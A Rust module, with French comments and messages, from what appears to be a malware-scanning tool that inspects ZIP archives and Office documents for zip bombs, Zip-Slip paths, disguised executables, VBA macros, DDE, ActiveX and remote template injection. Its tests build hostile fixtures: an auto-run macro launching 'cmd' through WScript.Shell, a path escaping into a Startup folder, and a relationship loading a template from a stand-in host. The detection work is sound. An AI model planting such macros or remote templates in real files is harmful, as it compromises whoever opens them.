//! Analyse des archives ZIP et des documents modernes (docx, xlsx, jar, apk…) : contenu, pièges et macros.

use std::io::Read;

use super::content::macro_findings;
use super::kinds::{extension, is_runnable_ext};
use super::model::{Finding, Level};

const MAX_ENTRIES: usize = 20_000;
const MAX_MEMBER_READ: u64 = 8 * 1024 * 1024;

fn is_archive_ext(ext: &str) -> bool {
    matches!(ext, "zip" | "rar" | "7z" | "gz" | "tgz" | "iso" | "img" | "jar" | "cab" | "xz" | "bz2")
}

pub fn analyze_zip(bytes: &[u8], file_ext: &str) -> Vec<Finding> {
    let mut out = Vec::new();
    let mut zip = match zip::ZipArchive::new(std::io::Cursor::new(bytes)) {
        Ok(z) => z,
        Err(e) => {
            out.push(Finding::new(Level::Medium, "Archive illisible", format!("Le fichier annonce une archive ZIP mais ne peut pas être lue ({e}). Corrompue, tronquée ou construite pour tromper les outils."), "Retéléchargez-la ; n'en extrayez rien tant qu'elle n'est pas saine."));
            return out;
        }
    };
    let count = zip.len();
    out.push(Finding::info("Contenu de l'archive", format!("{count} élément(s).")));
    if count > MAX_ENTRIES {
        out.push(Finding::new(Level::Medium, "Nombre d'éléments démesuré", format!("{count} éléments : l'analyse est limitée aux {MAX_ENTRIES} premiers. Typique d'une archive-bombe."), "Ne l'extrayez pas."));
    }
    let mut declared: u64 = 0;
    let mut packed: u64 = 0;
    let mut encrypted = 0usize;
    let mut runnable: Vec<String> = Vec::new();
    let mut double: Vec<String> = Vec::new();
    let mut nested: Vec<String> = Vec::new();
    let mut slip: Vec<String> = Vec::new();
    let mut has_vba: Option<String> = None;
    let mut ooxml = false;
    let mut external: Vec<String> = Vec::new();
    let mut flags: Vec<(String, &'static str)> = Vec::new();
    let mut vba_scan: Vec<(String, Vec<u8>)> = Vec::new();

    for i in 0..count.min(MAX_ENTRIES) {
        let Ok(entry) = zip.by_index_raw(i) else { continue };
        let name = entry.name().to_string();
        declared = declared.saturating_add(entry.size());
        packed = packed.saturating_add(entry.compressed_size());
        if entry.encrypted() {
            encrypted += 1;
        }
        let lower = name.to_lowercase();
        let norm = lower.replace('\\', "/");
        if norm.starts_with('/') || norm.contains("../") || norm.starts_with("..") || (norm.len() > 2 && norm.as_bytes()[1] == b':') {
            slip.push(name.clone());
        }
        let ext = extension(&name);
        if norm.ends_with('/') {
            continue;
        }
        if lower == "[content_types].xml" || lower.starts_with("word/") || lower.starts_with("xl/") || lower.starts_with("ppt/") {
            ooxml = true;
        }
        if lower.ends_with("vbaproject.bin") {
            has_vba = Some(name.clone());
            if !entry.encrypted() && entry.size() <= MAX_MEMBER_READ {
                let mut buf = Vec::new();
                drop(entry);
                if let Ok(mut e) = zip.by_index(i) {
                    let _ = e.by_ref().take(MAX_MEMBER_READ).read_to_end(&mut buf);
                    vba_scan.push((name.clone(), buf));
                }
            }
            continue;
        }
        if is_runnable_ext(&ext) {
            let parts: Vec<&str> = name.rsplit(['/', '\\']).next().unwrap_or(&name).split('.').collect();
            if parts.len() >= 3 && matches!(parts[parts.len() - 2].to_lowercase().as_str(), "pdf" | "doc" | "docx" | "xls" | "xlsx" | "jpg" | "jpeg" | "png" | "txt" | "mp3" | "mp4") {
                double.push(name.clone());
            }
            if !(file_ext == "jar" || file_ext == "apk") || ext != "class" {
                runnable.push(name.clone());
            }
        }
        if is_archive_ext(&ext) && ext != "jar" {
            nested.push(name.clone());
        }
        if lower.ends_with(".rels") && !entry.encrypted() && entry.size() < 1_000_000 {
            flags.push((name.clone(), "rels"));
        }
        if lower.contains("ddelink") || lower.contains("oleobject") || lower.contains("/embeddings/") || lower.contains("activex") {
            flags.push((name.clone(), "embedded"));
        }
    }

    // Seconde passe : relations externes (injection de modèle distant).
    let rels: Vec<String> = flags.iter().filter(|(_, k)| *k == "rels").map(|(n, _)| n.clone()).collect();
    for r in rels {
        if let Ok(mut e) = zip.by_name(&r) {
            let mut s = String::new();
            let _ = e.by_ref().take(1_000_000).read_to_string(&mut s);
            let low = s.to_lowercase();
            if low.contains("targetmode=\"external\"") && (low.contains("attachedtemplate") || low.contains("oleobject") || low.contains("frame") || low.contains("subdocument")) {
                external.push(r.clone());
            }
        }
    }

    let ratio = if packed > 0 { declared / packed.max(1) } else { 0 };
    if declared > 4 * 1024 * 1024 * 1024 || (ratio > 200 && declared > 100 * 1024 * 1024) {
        out.push(Finding::new(Level::High, "Archive-bombe probable", format!("Taille déclarée après extraction : {} Mo pour {} Ko compressés (rapport {}×). L'extraire peut saturer le disque.", declared / 1024 / 1024, packed / 1024, ratio), "Ne l'extrayez pas."));
    }
    if !slip.is_empty() {
        out.push(Finding::new(Level::High, "Chemins piégés dans l'archive (Zip-Slip)", format!("Des éléments sortent du dossier d'extraction ou visent un chemin absolu, par exemple « {} ». Certains outils d'extraction les écriraient n'importe où sur le disque.", slip[0]), "Ne l'extrayez pas avec un outil non mis à jour."));
    }
    if encrypted > 0 {
        out.push(Finding::new(Level::Medium, "Éléments protégés par mot de passe", format!("{encrypted} élément(s) chiffré(s) : leur contenu ne peut pas être analysé. Les logiciels malveillants envoyés par courriel utilisent souvent ce procédé pour échapper aux antivirus."), "Extrayez-les seulement si vous attendiez ce fichier, puis analysez le résultat."));
    }
    if !double.is_empty() {
        out.push(Finding::new(Level::Critical, "Programme déguisé dans l'archive", format!("« {} » : fausse extension de document devant une extension de programme.", double[0]), "Ne l'ouvrez pas."));
    }
    let is_container = matches!(file_ext, "jar" | "apk" | "docx" | "xlsx" | "pptx" | "docm" | "xlsm" | "pptm" | "dotm" | "odt" | "ods" | "odp");
    if !runnable.is_empty() && !is_container {
        let shown: Vec<&str> = runnable.iter().take(3).map(String::as_str).collect();
        out.push(Finding::new(Level::Medium, "Programmes ou scripts dans l'archive", format!("{} élément(s) exécutable(s), dont : {}.", runnable.len(), shown.join(", ")), "Extrayez-les dans un dossier séparé, puis analysez-les un à un avant d'en lancer un."));
    } else if !runnable.is_empty() && matches!(file_ext, "docx" | "xlsx" | "pptx" | "docm" | "xlsm" | "pptm" | "odt" | "ods" | "odp") {
        out.push(Finding::new(Level::High, "Programme caché dans un document", format!("Un document Office ne contient jamais de programme, mais celui-ci embarque « {} ».", runnable[0]), "Ne l'ouvrez pas."));
    }
    if !nested.is_empty() {
        out.push(Finding::new(Level::Low, "Archive dans l'archive", format!("« {} » : les archives imbriquées servent à cacher le contenu aux analyseurs.", nested[0]), "Analysez aussi son contenu une fois extrait."));
    }
    if let Some(vba) = &has_vba {
        let mut found = false;
        for (_, data) in &vba_scan {
            let f = macro_findings(data, "Document Office moderne");
            if !f.is_empty() {
                found = true;
                out.extend(f);
            }
        }
        if !found {
            out.push(Finding::new(Level::Medium, "Document Office moderne : contient des macros", format!("Le fichier « {vba} » contient du code VBA."), "N'activez les macros que si vous attendiez ce document d'une source de confiance."));
        }
    } else if matches!(file_ext, "docm" | "xlsm" | "pptm" | "dotm" | "xlam") && ooxml {
        out.push(Finding::info("Format avec macros", "L'extension annonce un document pouvant contenir des macros ; aucune n'a été trouvée."));
    }
    if !external.is_empty() {
        out.push(Finding::new(Level::High, "Document qui charge un modèle ou un objet distant", format!("« {} » désigne une ressource externe : le document télécharge du contenu à l'ouverture (injection de modèle).", external[0]), "Ne l'ouvrez pas."));
    }
    if ooxml {
        if flags.iter().any(|(n, k)| *k == "embedded" && n.to_lowercase().contains("ddelink")) {
            out.push(Finding::new(Level::High, "Liens DDE dans le document", "DDE permet de lancer une commande depuis un document.", "Ne l'ouvrez pas."));
        }
        let embeds = flags.iter().filter(|(n, k)| *k == "embedded" && (n.to_lowercase().contains("/embeddings/") || n.to_lowercase().contains("oleobject"))).count();
        if embeds > 0 {
            out.push(Finding::new(Level::Medium, "Objets intégrés au document", format!("{embeds} objet(s) intégré(s) : des fichiers cachés dans le document."), "Ne double-cliquez sur aucun objet intégré."));
        }
        if flags.iter().any(|(n, k)| *k == "embedded" && n.to_lowercase().contains("activex")) {
            out.push(Finding::new(Level::Medium, "Contrôles ActiveX", "Le document embarque des contrôles ActiveX, exploités par d'anciennes attaques.", "N'autorisez pas leur exécution."));
        }
    }
    out
}

/// Archives que l'on ne sait pas ouvrir.
pub fn opaque_archive(label: &str) -> Finding {
    Finding::new(Level::Low, "Contenu non analysé", format!("{label} : le contenu n'a pas été ouvert. Un programme malveillant peut s'y trouver."), "Extrayez l'archive dans un dossier séparé, puis analysez chaque fichier avec cet outil.")
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;

    fn build(files: &[(&str, &[u8])]) -> Vec<u8> {
        let mut buf = std::io::Cursor::new(Vec::new());
        {
            let mut w = zip::ZipWriter::new(&mut buf);
            let opts = zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Deflated);
            for (name, data) in files {
                w.start_file(*name, opts).unwrap();
                w.write_all(data).unwrap();
            }
            w.finish().unwrap();
        }
        buf.into_inner()
    }

    fn has(f: &[Finding], start: &str) -> Option<Level> {
        f.iter().find(|f| f.title.starts_with(start)).map(|f| f.level)
    }

    fn titles(f: &[Finding]) -> Vec<String> {
        f.iter().map(|f| f.title.clone()).collect()
    }

    #[test]
    fn executables_and_double_extensions_in_zip() {
        let z = build(&[("facture.pdf.exe", b"MZ"), ("readme.txt", b"hello"), ("outil.exe", b"MZ")]);
        let f = analyze_zip(&z, "zip");
        assert_eq!(has(&f, "Programme déguisé dans l'archive"), Some(Level::Critical), "{:?}", titles(&f));
        assert_eq!(has(&f, "Programmes ou scripts dans l'archive"), Some(Level::Medium));
    }

    #[test]
    fn a_plain_zip_is_quiet() {
        let z = build(&[("notes.txt", b"hello"), ("photo.jpg", b"jpeg")]);
        let f = analyze_zip(&z, "zip");
        assert!(f.iter().all(|f| f.level == Level::Info), "{:?}", titles(&f));
    }

    #[test]
    fn zip_slip_paths_are_flagged() {
        let z = build(&[("../../Startup/evil.bat", b"x"), ("ok.txt", b"y")]);
        let f = analyze_zip(&z, "zip");
        assert_eq!(has(&f, "Chemins piégés"), Some(Level::High), "{:?}", titles(&f));
    }

    #[test]
    fn nested_archives_are_noted() {
        let inner = build(&[("a.txt", b"x")]);
        let z = build(&[("inner.zip", &inner)]);
        assert_eq!(has(&analyze_zip(&z, "zip"), "Archive dans l'archive"), Some(Level::Low));
    }

    #[test]
    fn office_macros_are_found_inside_modern_documents() {
        let vba = b"_VBA_PROJECT Attribute VB_Name = \"ThisDocument\" Sub Document_Open() CreateObject(\"WScript.Shell\").Run \"cmd\" End Sub";
        let z = build(&[("[Content_Types].xml", b"<Types/>"), ("word/document.xml", b"<w/>"), ("word/vbaProject.bin", vba)]);
        let f = analyze_zip(&z, "docm");
        assert_eq!(has(&f, "Document Office moderne : macro qui se lance seule"), Some(Level::Critical), "{:?}", titles(&f));
        let clean = build(&[("[Content_Types].xml", b"<Types/>"), ("word/document.xml", b"<w/>")]);
        assert!(analyze_zip(&clean, "docx").iter().all(|f| f.level == Level::Info));
    }

    #[test]
    fn remote_template_injection_is_flagged() {
        let rels = br#"<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>"#;
        let z = build(&[("[Content_Types].xml", b"<Types/>"), ("word/document.xml", b"<w/>"), ("word/_rels/settings.xml.rels", rels)]);
        assert_eq!(has(&analyze_zip(&z, "docx"), "Document qui charge un modèle"), Some(Level::High));
    }

    #[test]
    fn programs_inside_office_documents_are_high() {
        let z = build(&[("[Content_Types].xml", b"<Types/>"), ("word/document.xml", b"<w/>"), ("word/payload.exe", b"MZ")]);
        assert_eq!(has(&analyze_zip(&z, "docx"), "Programme caché dans un document"), Some(Level::High));
    }

    #[test]
    fn broken_zip_is_reported() {
        let mut z = build(&[("a.txt", b"hello world")]);
        z.truncate(z.len() - 10);
        assert_eq!(has(&analyze_zip(&z, "zip"), "Archive illisible"), Some(Level::Medium));
    }
}
